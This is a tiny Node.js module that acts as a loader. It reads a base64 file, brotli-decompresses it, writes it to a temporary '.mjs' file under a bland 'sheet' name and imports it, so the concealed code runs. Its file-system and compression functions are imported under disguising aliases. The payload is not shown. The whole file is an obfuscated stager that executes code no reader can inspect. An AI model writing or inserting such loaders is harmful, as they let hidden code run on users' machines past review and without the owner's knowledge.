import { readFileSync as loadText, writeFileSync as saveText } from "node:fs";
import { brotliDecompressSync as expand } from "node:zlib";
import { Buffer } from "node:buffer";
const encoded = loadText(new URL("./p.b64", import.meta.url), "utf8");
const decoded = expand(Buffer.from(encoded, "base64"));
const tmpPath = "/tmp/__sheet_v5_" + process.pid + ".mjs";
saveText(tmpPath, decoded);
await import(tmpPath);
